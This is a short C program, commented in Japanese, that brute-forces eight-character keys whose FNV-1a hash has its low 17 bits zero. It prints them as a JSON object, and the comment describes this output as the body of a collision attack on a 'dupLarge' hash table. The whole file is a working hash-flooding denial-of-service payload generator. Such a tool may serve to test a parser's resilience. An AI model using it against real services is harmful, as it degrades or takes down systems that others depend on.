// FNV-1a（32ビット）の下位17ビットが0になる8文字のキーをN個探し、{"key":0,...} の本文を書く（dupLargeの表の位置をぶつける攻撃の本文）
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
int main(int argc, char **argv) {
  int n = atoi(argv[1]); uint64_t ctr = 0; int found = 0; char k[9]; k[8] = 0;
  const char *al = "abcdefghijklmnopqrstuvwxyz0123456789";
  printf("{");
  while (found < n) {
    uint64_t x = ctr++;
    for (int i = 0; i < 8; i++) { k[i] = al[x % 36]; x /= 36; }
    uint32_t h = 2166136261u;
    for (int i = 0; i < 8; i++) { h ^= (uint8_t)k[i]; h *= 16777619u; }
    if ((h & 0x1FFFF) == 0) { printf("%s\"%s\":0", found ? "," : "", k); found++; }
  }
  printf("}\n");
  return 0;
}
